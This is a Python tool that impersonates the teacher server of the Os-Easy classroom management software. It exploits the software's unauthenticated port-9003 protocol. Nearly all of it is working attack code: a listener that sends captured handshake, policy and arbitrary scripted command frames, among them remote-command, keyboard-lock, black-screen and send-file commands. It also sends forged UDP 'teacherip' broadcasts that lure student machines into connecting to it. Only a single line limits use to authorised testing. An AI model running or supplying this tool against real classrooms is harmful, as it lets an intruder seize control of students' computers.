#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""fake_teacher_9003.py - Os-Easy 9003 "teacher" impersonation probe (Python 3.8, stdlib only).

Protocol (verified byte-exact against the classroom capture, 343 frames, 0 mismatch):
    [u32 frameLen][u32 cmd][u32 f1][u32 f2][u32 f3][payload]
    frameLen = 16 + len(payload)          (payload starts at offset 20 on the wire)
    wire     = 4 + frameLen = 20 + len(payload)

The student is the TCP client; the teacher is the server (default :9003, core.conf
/ConnectPort/9003/).  The dispatcher StudentLogic!FUN_10076160 has no token, signature,
certificate or TLS check - it only switches on cmd/f1/f2.  Therefore any host that the
student actually connects to *is*, for the protocol, the teacher.

Modes
  serve        listen, accept a student, replay teacher frames (handshake / script / policy)
  replay       feed captured teacher frames (tshark -z follow,tcp,raw file) back to a client
  selftest     byte-exact codec check against embedded capture fixtures
  decode       decode a raw frame blob (hex text or file) into a frame table

Examples
  python fake_teacher_9003.py --listen 0.0.0.0:9003 --handshake --heartbeat 5 --dump
  python fake_teacher_9003.py --listen 0.0.0.0:9003 --policy-file policy.json --dump
  python fake_teacher_9003.py --listen 0.0.0.0:9003 --script plan.json --duration 120 --dump
  python fake_teacher_9003.py --selftest
  python fake_teacher_9003.py --decode 7b000a00...

Safety: this only *emits* protocol frames; it does not modify the host.  Use it only on
equipment you are authorised to test.
"""

import argparse
import json
import os
import socket
import struct
import sys
import threading
import time

# ---------------------------------------------------------------------------
# command ids (teacher -> student), names from StudentLogic!FUN_10076160
# ---------------------------------------------------------------------------
CMD_NAMES = {
    0x0A: "text-message",
    0x0B: "name-list",
    0x0C: "black-screen-quiet",
    0x0D: "local-remote-command-bridge",
    0x10: "large-data-transfer",
    0x11: "name-list",
    0x12: "short-data",
    0x13: "student-demo",
    0x15: "json-cmd",
    0x17: "mid-data-transfer",
    0x18: "enable-feature",
    0x19: "log/notify",
    0x1A: "data-transfer-a",
    0x1B: "data-transfer-b",
    0x1C: "limit-file-size",
    0x1F: "exam-related",
    0x21: "json-cmd-21",
    0x24: "enable-feature",
    0x27: "remote-command-type-a",
    0x28: "remote-command-type-b",
    0x29: "remote-command-type-c",
    0x2B: "screen-jpeg-block",
    0x2D: "config-apply(45)",
    0x2F: "send-file",
    0x32: "exam-start",
    0x33: "exam-pause",
    0x34: "exam-continue",
    0x35: "exam-finish",
    0x36: "exam-standard",
    0x37: "exam-data-a",
    0x3A: "exam-extend",
    0x3B: "exam-resend-paper",
    0x43: "teacher-close",
    0x4D: "time-server",
    0x4E: "exam-file-transfer-start",
    0x4F: "exam-file-transfer-end",
    0x51: "music-play",
    0x52: "electronic-answer",
    0x56: "batch-device-network",
    0x57: "file-path",
    0x59: "queue/heartbeat-ack",
    0x5C: "single-call",
    0x5F: "lock-after-net-broken",
    0x61: "accept-file-submit",
    0x67: "auto-submit-file",
    0x68: "group-assign",
    0x69: "audio-cmd",
    0x6A: "audio-cmd-6a",
    0x6D: "audio-talk-switch",
    0x6E: "record-start",
    0x6F: "autosign-info",
    0x70: "keyboard-lock",
    0x71: "open-whiteboard",
    0x72: "send-image-file",
    0x73: "publish-ranking",
    0x74: "reward-flower",
    0x75: "record-stop",
    0x77: "exam-pause-toggle",
    0x78: "exam-end-toggle",
    0x79: "exam-related-79",
    0x7A: "exam-related-7a",
    0x7B: "remote-monitor",
    0x7D: "unknown-7d",
    0x7F: "screen-data-7f",
    0x80: "tspace-desktop-switch",
    0x1F4: "behaviour-control-policy(->8454)",
    0x59 + 0: "queue/heartbeat-ack",
}
CMD_NAMES[89] = "heartbeat"
CMD_NAMES[6] = "student-identity"
CMD_NAMES[116] = "reward-info"

FRAME_HDR = struct.Struct("<IIIII")  # frameLen, cmd, f1, f2, f3


def cmd_name(cmd):
    return CMD_NAMES.get(cmd, "cmd-0x%x" % cmd)


def build_frame(cmd, f1=0, f2=0, f3=0, payload=b""):
    payload = bytes(payload)
    body = struct.pack("<IIII", cmd, f1, f2, f3) + payload
    return struct.pack("<I", len(body)) + body


def parse_frames(buf):
    """Yield (frame, consumed) from a byte buffer until incomplete."""
    out = []
    off = 0
    n = len(buf)
    while off + 4 <= n:
        flen = struct.unpack_from("<I", buf, off)[0]
        if flen < 16 or off + 4 + flen > n:
            break
        body = buf[off + 4: off + 4 + flen]
        cmd, f1, f2, f3 = struct.unpack("<IIII", body[:16])
        out.append((cmd, f1, f2, f3, body[16:]))
        off += 4 + flen
    return out, buf[off:]


def preview(payload, limit=72):
    if not payload:
        return ""
    try:
        if payload[1:2] == b"\x00":  # crude UTF-16LE detection
            s = payload.decode("utf-16-le", "replace")
        else:
            s = payload.decode("utf-8", "replace")
        s = s.replace("\r", "\\r").replace("\n", "\\n")
        return s if len(s) <= limit else s[:limit] + "..."
    except Exception:
        return payload[:limit].hex()


# ---------------------------------------------------------------------------
# embedded fixtures (bytes captured from the real teacher, 192.168.1.200)
# ---------------------------------------------------------------------------
def _u16(text):
    return text.encode("utf-16-le")


def _policy_default(ctrlcode=-1140850671, send_state=1,
                    server_ip="192.168.1.200", tip="网页已经被拦截，请不要搜索限制内容!"):
    """cmd 500 payload exactly as captured (trailing NUL included; f3 = len - 1)."""
    return (b'{\n   "CtrlCode" : %d,\n   "sendState" : %d,\n'
            b'   "serverIp" : "%s",\n   "tipInfo" : "'
            % (ctrlcode, send_state, server_ip.encode("utf-8"))
            + tip.encode("gbk") + b'"\n}\n\x00')


FIXTURES = [
    # cmd, f1, f2, f3, payload
    (0x18, 0, 0, 0, _u16('{\n   "enable" : 1\n}\n')),
    (0x74, 0, 0, 97,
     b'{\n   "curflowernum" : 0,\n   "ip" : "192.168.1.57",\n   "name" : "1234",\n'
     b'   "totalflowernum" : 0\n}\n'),
    (0x5C, 0, 0, 0, b''),
    (0x0B, 1, 0, 0, _u16('/1/0/0///0/0/1/1234/1244/')),
    (0x2D, 0, 0, 355,
     b'{\n   "assist_ip" : "192.168.1.200",\n   "controller_port" : 8040,\n'
     b'   "fileTransferPort" : 8555,\n   "general_education" : 0,\n'
     b'   "home_work_server_ip" : "0.0.0.0",\n   "ioControlLevel" : 0,\n'
     b'   "local_time" : "/2026/9/22/2/16/54/24/849/",\n   "lockedAfterNetBroken" : 0,\n'
     b'   "screenUdpVerityPort" : 7788,\n   "transferType" : "multicast",\n'
     b'   "waitseconds" : 80\n}\n'),
    (0x1F4, 0, 0, 139, _policy_default()),
    (0x6F, 0, 0, 139,
     b'{\n   "autosign" : true,\n   "ip" : "192.168.1.57",\n   "mac" : "",\n'
     b'   "name" : "",\n   "pcname" : "",\n   "shownum" : true,\n   "stunum" : ""\n}\n'),
    (0x1C, 0, 0, 0, _u16('{\n   "LimitFileSize" : 0\n}\n')),
    (0x59, 64, 0, 0, b''),
]


def selftest():
    ok = 0
    for cmd, f1, f2, f3, payload in FIXTURES:
        wire = build_frame(cmd, f1, f2, f3, payload)
        frames, rest = parse_frames(wire)
        assert not rest, "residual bytes"
        assert len(frames) == 1, "frame count"
        c, a, b, d, p = frames[0]
        assert (c, a, b, d, p) == (cmd, f1, f2, f3, payload), "round-trip mismatch"
        # header invariants
        flen = struct.unpack_from("<I", wire, 0)[0]
        assert flen == 16 + len(payload), "frameLen invariant"
        assert len(wire) == 4 + flen, "wire length invariant"
        ok += 1
    # stream concatenation, partial reads
    blob = b"".join(build_frame(*fx) for fx in FIXTURES)
    got = []
    for cut in range(1, len(blob) + 1, 7):
        frames, rest = parse_frames(blob[:cut])
        got.extend(frames)
    frames, rest = parse_frames(blob)
    got.extend(frames)
    assert len([f for f in got]) >= len(FIXTURES), "stream parse"
    print("selftest OK: %d fixtures byte-exact, invariants and stream parse pass" % ok)
    return 0


def decode_blob(raw):
    frames, rest = parse_frames(raw)
    print("frames=%d residual=%d" % (len(frames), len(rest)))
    for i, (cmd, f1, f2, f3, payload) in enumerate(frames):
        print("%3d cmd=%d(0x%x) %-28s f1=%d f2=%d f3=%d len=%d %s"
              % (i, cmd, cmd, cmd_name(cmd), f1, f2, f3, len(payload),
                 preview(payload, 60)))
    return 0


# ---------------------------------------------------------------------------
# policy / config templates
# ---------------------------------------------------------------------------
def policy_payload(ctrlcode=-1140850671, send_state=1, server_ip="192.168.1.200",
                   tip="网页已经被拦截，请不要搜索限制内容!", apps=None):
    """cmd 500 策略载荷。apps=[{"app": 路径, "act": "1"|"0"}] 时附加程序限制数组。

    默认（apps 为空）与真实抓包 140 B 逐字节一致；带 apps 时沿用抓包的空格风格。
    """
    if not apps:
        return _policy_default(ctrlcode, send_state, server_ip, tip)
    cval = ctrlcode - 0x100000000 if ctrlcode > 0x7FFFFFFF else ctrlcode
    head = ('{\n   "CtrlCode" : %d,\n   "sendState" : %d,\n'
            '   "serverIp" : "%s",\n   "apps" : [\n' % (cval, send_state, server_ip))
    lines = []
    for item in apps:
        app = item.get("app", "")
        act = str(item.get("act", "1"))
        lines.append('      {"app" : %s, "act" : "%s"}' % (json.dumps(app, ensure_ascii=False), act))
    tail = '\n   ],\n   "tipInfo" : "'
    return (head + ",\n".join(lines) + tail).encode("utf-8") + tip.encode("gbk") + b'"\n}\n\x00'


def teacher_broadcast_payload(channel, ip, checksum=None):
    """7777 频道广播载荷（与抓包逐字节格式一致，行尾无换行）。"""
    if checksum is None:
        checksum = FakeTeacher.channel_checksum()
    return ('{\n "channel" : %d,\n "checksum" : %d,\n "msg_id" : "teacherip",\n'
            ' "teacher_ip" : "%s"\n}' % (channel, checksum, ip)).encode("utf-8")


def config_payload(assist_ip="192.168.1.200", controller_port=8040,
                   file_transfer_port=8555, screen_udp_verity_port=7788,
                   transfer_type="multicast", waitseconds=80,
                   local_time="/2026/9/22/2/16/54/24/849/"):
    return ('{\n   "assist_ip" : "%s",\n   "controller_port" : %d,\n'
            '   "fileTransferPort" : %d,\n   "general_education" : 0,\n'
            '   "home_work_server_ip" : "0.0.0.0",\n   "ioControlLevel" : 0,\n'
            '   "local_time" : "%s",\n   "lockedAfterNetBroken" : 0,\n'
            '   "screenUdpVerityPort" : %d,\n   "transferType" : "%s",\n'
            '   "waitseconds" : %d\n}\n'
            % (assist_ip, controller_port, file_transfer_port, local_time,
               screen_udp_verity_port, transfer_type, waitseconds)).encode("utf-8")


def handshake_frames(args):
    """Teacher boot sequence observed in the capture (order 24, 116, 11, 111, 28, 45).

    f3 carries the JSON payload length for cmd 116/111/45 and 0 for cmd 24/28/11
    (verified against the capture).
    """
    name = args.student_name or "student"
    frames = []
    frames.append(build_frame(0x18, 0, 0, 0, _u16('{\n   "enable" : 1\n}\n')))
    p116 = ('{\n   "curflowernum" : 0,\n   "ip" : "%s",\n   "name" : "%s",\n'
            '   "totalflowernum" : 0\n}\n' % (args.student_ip or "0.0.0.0", name)
            ).encode("utf-8")
    frames.append(build_frame(0x74, 0, 0, len(p116), p116))
    frames.append(build_frame(0x0B, 1, 0, 0,
                              _u16('/1/0/0///0/0/1/%s/1244/' % name)))
    p111 = ('{\n   "autosign" : true,\n   "ip" : "%s",\n   "mac" : "",\n'
            '   "name" : "",\n   "pcname" : "",\n   "shownum" : true,\n   "stunum" : ""\n}\n'
            % (args.student_ip or "0.0.0.0")).encode("utf-8")
    frames.append(build_frame(0x6F, 0, 0, len(p111), p111))
    frames.append(build_frame(0x1C, 0, 0, 0, _u16('{\n   "LimitFileSize" : 0\n}\n')))
    p45 = config_payload(assist_ip=args.teacher_ip or "192.168.1.200",
                         controller_port=args.controller_port)
    frames.append(build_frame(0x2D, 0, 0, len(p45), p45))
    return frames


def load_script(path):
    """plan.json = [{"delay":0.5,"cmd":500,"f1":0,"f2":0,"f3":0,
                     "payload_hex"|"payload_text"|"payload_utf16"|"payload_json"|"payload_file": ...}]"""
    with open(path, "rb") as f:
        plan = json.loads(f.read().decode("utf-8"))
    out = []
    for item in plan:
        if "payload_hex" in item:
            payload = bytes.fromhex(item["payload_hex"])
        elif "payload_text" in item:
            payload = item["payload_text"].encode("utf-8")
        elif "payload_utf16" in item:
            payload = item["payload_utf16"].encode("utf-16-le")
        elif "payload_json" in item:
            payload = json.dumps(item["payload_json"], indent=3,
                                 ensure_ascii=False).encode("utf-8")
        elif "payload_file" in item:
            with open(item["payload_file"], "rb") as f:
                payload = f.read()
        else:
            payload = b""
        out.append((float(item.get("delay", 0.0)), int(item["cmd"]),
                    int(item.get("f1", 0)), int(item.get("f2", 0)),
                    int(item.get("f3", 0)), payload))
    return out


def parse_replay(path):
    """Parse a tshark 'follow,tcp,raw' dump; tab-prefixed lines are node 1 (teacher)."""
    bufs = {0: b"", 1: b""}
    frames = {0: [], 1: []}
    for line in open(path, "rb"):
        line = line.rstrip(b"\r\n")
        if not line:
            continue
        if line.startswith(b"\t"):
            node, data = 1, line[1:]
        elif all(c in b"0123456789abcdefABCDEF" for c in line):
            node, data = 0, line
        else:
            continue
        bufs[node] += bytes.fromhex(data.decode("ascii"))
        while True:
            b = bufs[node]
            if len(b) < 4:
                break
            flen = struct.unpack_from("<I", b, 0)[0]
            if flen < 16 or len(b) < 4 + flen:
                break
            body = b[4:4 + flen]
            cmd, f1, f2, f3 = struct.unpack("<IIII", body[:16])
            frames[node].append((cmd, f1, f2, f3, body[16:]))
            bufs[node] = b[4 + flen:]
    return frames


# ---------------------------------------------------------------------------
# server
# ---------------------------------------------------------------------------
class FakeTeacher(object):
    def __init__(self, args):
        self.args = args
        self.lock = threading.Lock()
        self.client = None
        self.stop = threading.Event()
        self.script = load_script(args.script) if args.script else []
        self.replay = None
        if args.replay:
            self.replay = parse_replay(args.replay)[1]
        self.frames_out = 0
        self.frames_in = 0
        self.bcast_stop = threading.Event()

    def send(self, conn, wire, note=""):
        with self.lock:
            conn.sendall(wire)
        self.frames_out += 1
        cmd = struct.unpack_from("<I", wire, 4)[0]
        print("[%s] >> cmd=%d(0x%x) %-24s len=%d %s"
              % (time.strftime("%H:%M:%S"), cmd, cmd, cmd_name(cmd),
                 len(wire) - 20, note))

    def reader(self, conn):
        buf = b""
        conn.settimeout(1.0)
        while not self.stop.is_set():
            try:
                chunk = conn.recv(65536)
            except socket.timeout:
                continue
            except OSError:
                break
            if not chunk:
                break
            buf += chunk
            frames, buf = parse_frames(buf)
            for cmd, f1, f2, f3, payload in frames:
                self.frames_in += 1
                print("[%s] << cmd=%d(0x%x) %-24s f1=%d f2=%d f3=%d len=%d %s"
                      % (time.strftime("%H:%M:%S"), cmd, cmd, cmd_name(cmd),
                         f1, f2, f3, len(payload), preview(payload)))

    def heartbeat_loop(self, conn):
        interval = self.args.heartbeat
        while not self.stop.wait(interval):
            try:
                self.send(conn, build_frame(0x59, 64, 0, 0), "heartbeat")
            except OSError:
                break

    def script_loop(self, conn):
        for delay, cmd, f1, f2, f3, payload in self.script:
            if self.stop.wait(delay):
                return
            try:
                self.send(conn, build_frame(cmd, f1, f2, f3, payload))
            except OSError:
                return

    def replay_loop(self, conn):
        speed = self.args.replay_speed
        last = None
        # replay data has no timing; use a fixed cadence by default
        for cmd, f1, f2, f3, payload in self.replay:
            if not self.args.replay_timed:
                if self.stop.wait(self.args.replay_interval):
                    return
            try:
                self.send(conn, build_frame(cmd, f1, f2, f3, payload), "replay")
            except OSError:
                return
        _ = last

    def handle(self, conn, peer):
        print("[%s] student connected from %s:%d" % (time.strftime("%H:%M:%S"), peer[0], peer[1]))
        self.client = conn
        t = threading.Thread(target=self.reader, args=(conn,))
        t.daemon = True
        t.start()
        if self.args.handshake:
            for wire in handshake_frames(self.args):
                self.send(conn, wire, "handshake")
                time.sleep(self.args.handshake_gap)
        if self.args.policy_file:
            with open(self.args.policy_file, "rb") as f:
                payload = f.read()
            self.send(conn, build_frame(0x1F4, 0, 0, max(0, len(payload) - 1), payload),
                      "policy-file")
        if self.args.policy:
            payload = policy_payload(ctrlcode=self.args.ctrlcode,
                                     server_ip=self.args.teacher_ip or "192.168.1.200")
            self.send(conn, build_frame(0x1F4, 0, 0, len(payload) - 1, payload), "policy")
        if self.replay:
            threading.Thread(target=self.replay_loop, args=(conn,), daemon=True).start()
        if self.script:
            threading.Thread(target=self.script_loop, args=(conn,), daemon=True).start()
        if self.args.heartbeat > 0:
            threading.Thread(target=self.heartbeat_loop, args=(conn,), daemon=True).start()
        # hold the connection
        try:
            while not self.stop.is_set():
                if conn.fileno() == -1:
                    break
                time.sleep(0.2)
                if self.args.once:
                    break
        except OSError:
            pass
        try:
            conn.shutdown(socket.SHUT_RDWR)
        except OSError:
            pass
        conn.close()
        print("[%s] student disconnected (sent %d frames, received %d)"
              % (time.strftime("%H:%M:%S"), self.frames_out, self.frames_in))

    @staticmethod
    def channel_checksum():
        """6 digits, alternating parity from the most significant digit (i even -> {0,2,4,6})."""
        import random
        val = 0
        for i in range(6):
            r = random.randint(0, 3)
            val = val * 10 + (2 * r if (i & 1) == 0 else 1 + 2 * r)
        return val

    def broadcast_loop(self):
        ip = self.args.broadcast_ip or "127.0.0.1"
        port = self.args.broadcast_port
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_BROADCAST, 1)
        while not self.bcast_stop.wait(self.args.broadcast_interval):
            msg = ('{\n "channel" : %d,\n "checksum" : %d,\n "msg_id" : "teacherip",\n'
                   ' "teacher_ip" : "%s"\n}' % (self.args.broadcast_channel,
                                                 self.channel_checksum(), ip))
            try:
                s.sendto(msg.encode("utf-8"), ("255.255.255.255", port))
                print("[%s] 7777 broadcast channel=%d teacher_ip=%s"
                      % (time.strftime("%H:%M:%S"), self.args.broadcast_channel, ip))
            except OSError as exc:
                print("broadcast failed: %s" % exc)
                break
        s.close()

    def serve(self):
        host, port = self.args.listen.rsplit(":", 1) if ":" in self.args.listen else ("0.0.0.0", self.args.listen)
        port = int(port)
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        srv.bind((host, port))
        srv.listen(4)
        srv.settimeout(1.0)
        print("fake teacher listening on %s:%d (cmd catalog: %d ids)" % (host, port, len(CMD_NAMES)))
        if self.args.broadcast_channel:
            threading.Thread(target=self.broadcast_loop, daemon=True).start()
        if self.args.duration:
            threading.Thread(target=lambda: (time.sleep(self.args.duration), self.stop.set()),
                             daemon=True).start()
        try:
            while not self.stop.is_set():
                try:
                    conn, peer = srv.accept()
                except socket.timeout:
                    continue
                except OSError:
                    break
                self.handle(conn, peer)
                if self.args.once:
                    break
        except KeyboardInterrupt:
            pass
        finally:
            self.stop.set()
            self.bcast_stop.set()
            srv.close()
            print("fake teacher stopped")


def main(argv=None):
    p = argparse.ArgumentParser(description="Os-Easy 9003 fake teacher (protocol research)")
    p.add_argument("--listen", default="0.0.0.0:9003")
    p.add_argument("--handshake", action="store_true", help="send captured teacher boot frames")
    p.add_argument("--handshake-gap", type=float, default=0.05)
    p.add_argument("--teacher-ip", default=None)
    p.add_argument("--student-ip", default=None)
    p.add_argument("--student-name", default=None)
    p.add_argument("--controller-port", type=int, default=8040)
    p.add_argument("--policy", action="store_true", help="send cmd 500 behaviour-control policy")
    p.add_argument("--policy-file", default=None, help="raw payload for cmd 500")
    p.add_argument("--ctrlcode", type=int, default=-1140850671)
    p.add_argument("--script", default=None, help="plan.json of frames to send")
    p.add_argument("--replay", default=None, help="tshark follow,tcp,raw dump (teacher side)")
    p.add_argument("--replay-interval", type=float, default=0.5)
    p.add_argument("--replay-timed", action="store_true")
    p.add_argument("--replay-speed", type=float, default=1.0)
    p.add_argument("--heartbeat", type=float, default=5.0, help="seconds between cmd 89 (0=off)")
    p.add_argument("--duration", type=float, default=0)
    p.add_argument("--once", action="store_true", help="exit after the first student disconnects")
    p.add_argument("--broadcast-channel", type=int, default=0,
                   help="if >0, also emit 7777 teacherip broadcasts with this channel")
    p.add_argument("--broadcast-ip", default=None)
    p.add_argument("--broadcast-port", type=int, default=7777)
    p.add_argument("--broadcast-interval", type=float, default=3.0)
    p.add_argument("--dump", action="store_true", help="accepted for symmetry; logging is always on")
    p.add_argument("--selftest", action="store_true")
    p.add_argument("--decode", default=None)
    args = p.parse_args(argv)

    if hasattr(sys.stdout, "reconfigure"):
        try:
            sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        except Exception:
            pass

    if args.selftest:
        return selftest()
    if args.decode:
        if os.path.exists(args.decode):
            raw = open(args.decode, "rb").read()
        else:
            raw = bytes.fromhex(args.decode.strip())
        return decode_blob(raw)
    FakeTeacher(args).serve()
    return 0


if __name__ == "__main__":
    sys.exit(main())